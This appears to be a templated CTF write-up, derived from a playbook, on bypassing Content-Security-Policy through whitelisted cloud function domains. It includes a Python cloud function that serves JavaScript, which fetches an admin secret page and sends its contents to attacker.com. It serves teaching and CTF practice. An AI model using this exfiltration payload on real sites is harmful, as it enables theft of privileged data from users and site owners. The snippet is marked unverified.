# CTF Web - Advanced Client-Side Attacks - CSP Bypass via Cloud Function Whitelisted Domain (BSidesSF 2025)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3B7489AE7A504033`
> Repository: ljagiello/ctf-skills
> Original path: ctf-web/client-side-advanced.md
> Source: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/client-side-advanced.md#csp-bypass-via-cloud-function-whitelisted-domain-bsidessf-2025
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** CTF Skills
**Difficulty:** 

## Description

When Content-Security-Policy whitelists cloud platform domains (e.g., *.us-central1.run.app, *.cloudfunctions.net, *.azurewebsites.net):

## Concept

Apply the documented CSP Bypass via Cloud Function Whitelisted Domain (BSidesSF 2025) technique when a challenge shows the same pattern.

## Objective

Apply the documented CSP Bypass via Cloud Function Whitelisted Domain (BSidesSF 2025) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently executed. Static parse check: 1/1 snippets parsed; none executed.

## Indicators

- When Content-Security-Policy whitelists cloud platform domains (e.g., *.us-central1.run.app, *.cloudfunctions.net, *.azurewebsites.net):
- CSP Bypass via Cloud Function Whitelisted Domain (BSidesSF 2025)

## Tools

python

## Phases

### analysis: Recognize CSP Bypass via Cloud Function Whitelisted Domain (BSidesSF 2025)

When Content-Security-Policy whitelists cloud platform domains (e.g., *.us-central1.run.app, *.cloudfunctions.net, *.azurewebsites.net):

### exploitation: CSP Bypass via Cloud Function Whitelisted Domain (BSidesSF 2025)

Apply the documented csp bypass via cloud function whitelisted domain (bsidessf 2025) technique with challenge-specific parameters and inspect the result.

```python
# Google Cloud Function that serves exfiltration JS
def serveIt(request):
    js = """
    var xhr = new XMLHttpRequest();
    xhr.open('GET', location.origin + '/admin/secret', true);
    xhr.onload = function() {
        fetch('https://attacker.com/log?flag=' + encodeURIComponent(xhr.responseText));
    };
    xhr.send(null);
    """
    return (js, 200, {'Content-Type': 'application/javascript',
                       'Access-Control-Allow-Origin': '*'})
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-web/client-side-advanced.md`
- Commit: `20d182d9377f0467830f314bb0f843cae4dbf55e`
- URL: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/client-side-advanced.md#csp-bypass-via-cloud-function-whitelisted-domain-bsidessf-2025

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
